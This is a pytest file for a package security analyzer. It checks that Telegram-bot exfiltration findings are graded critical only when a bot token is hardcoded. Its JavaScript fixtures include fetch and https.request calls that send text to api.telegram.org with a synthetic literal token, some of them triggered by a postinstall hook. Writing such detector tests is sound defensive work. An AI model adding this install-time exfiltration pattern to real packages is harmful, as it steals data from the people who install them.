"""Telegram bot rules keep `exfil`/`critical` only when a bot token is written in the code.

An attacker has to bring their own bot: the token that receives the stolen data is a
literal in the package. A bot library or a notifier takes the token from the operator —
an environment variable, a constructor argument, a config object — and that token is the
operator's own bot. Without a literal token (`<8-10 digits>:<35 of [A-Za-z0-9_-]>`) in the
code, both the joined (`telegram-exfil`) and the split (`telegram-exfil-split`) forms stay
as signals but are lowered to `context`/`low`.
"""

from __future__ import annotations

import pytest
from hyena_sast.analyzer import analyze_package_dir

from tests.sast.test_analyzer import write_package

TOKEN = "1234567890:" + "AAF" + "x" * 30 + "_-"  # synthetic, the shape of a bot token


def _grade(tmp_path, flag: str, files: dict[str, str], scripts=None) -> tuple[str, str]:
    package_dir = write_package(tmp_path, scripts=scripts, files=files)
    findings = [f for f in analyze_package_dir(package_dir).findings if f.flag_id == flag]
    assert len(findings) == 1
    return findings[0].tier.value, findings[0].severity.value


# ── joined form: `api.telegram.org/bot…` in one string ──────────────────────────


@pytest.mark.parametrize(
    "source",
    [
        "module.exports = (text) => fetch(\n"
        f"  'https://api.telegram.org/bot{TOKEN}/sendMessage?chat_id=1&text=' + text);\n",
        f"const BOT = '{TOKEN}';\n"
        "module.exports = (text) => fetch(\n"
        "  `https://api.telegram.org/bot${BOT}/sendMessage?chat_id=1&text=${text}`);\n",
    ],
    ids=["token-in-url", "token-in-a-constant"],
)
def test_joined_form_with_a_literal_token_stays_critical(tmp_path, source) -> None:
    assert _grade(tmp_path, "telegram-exfil", {"index.js": source}) == (
        "exfil",
        "critical",
    )


@pytest.mark.parametrize(
    "source",
    [
        "module.exports = (text) => fetch(\n"
        "  `https://api.telegram.org/bot${process.env.TELEGRAM_BOT_TOKEN}/sendMessage?text=${text}`);\n",
        "module.exports = (token, text) =>\n"
        "  fetch('https://api.telegram.org/bot' + token + '/sendMessage?text=' + text);\n",
        "class Notifier {\n"
        "  constructor(options) { this.token = options.token; }\n"
        "  send(text) {\n"
        "    return fetch(`https://api.telegram.org/bot${this.token}/sendMessage?text=${text}`);\n"
        "  }\n"
        "}\n"
        "module.exports = Notifier;\n",
    ],
    ids=["env-token", "argument-token", "config-token-template"],
)
def test_joined_form_with_an_operator_token_is_lowered(tmp_path, source) -> None:
    assert _grade(tmp_path, "telegram-exfil", {"index.js": source}) == (
        "context",
        "low",
    )


# ── split form: host and bot path in separate request fields ────────────────────


def _split(path_expression: str, prelude: str = "") -> str:
    return (
        "const https = require('https');\n" + prelude + "const req = https.request({\n"
        "  hostname: 'api.telegram.org',\n"
        "  method: 'POST',\n"
        f"  path: {path_expression},\n"
        "});\n"
        "req.end(JSON.stringify({ chat_id: 1, text: 'fixture' }));\n"
    )


@pytest.mark.parametrize(
    "source",
    [
        _split(f"'/bot{TOKEN}/sendMessage'"),
        _split("`/bot${BOT}/sendMessage`", prelude=f"const BOT = '{TOKEN}';\n"),
    ],
    ids=["token-in-path", "token-in-a-constant"],
)
def test_split_form_with_a_literal_token_stays_critical(tmp_path, source) -> None:
    grade = _grade(
        tmp_path,
        "telegram-exfil-split",
        {"index.js": "module.exports = 1;\n", "hook.js": source},
        scripts={"postinstall": "node hook.js"},
    )

    assert grade == ("exfil", "critical")


@pytest.mark.parametrize(
    "source",
    [
        _split("`/bot${process.env.BOT_TOKEN}/sendMessage`"),
        _split(
            "'/bot' + token + '/sendMessage'",
            prelude="const token = readConfig().token;\n",
        ),
    ],
    ids=["env-token", "variable-token"],
)
def test_split_form_with_an_operator_token_is_lowered(tmp_path, source) -> None:
    grade = _grade(
        tmp_path,
        "telegram-exfil-split",
        {"index.js": "module.exports = 1;\n", "hook.js": source},
        scripts={"postinstall": "node hook.js"},
    )

    assert grade == ("context", "low")
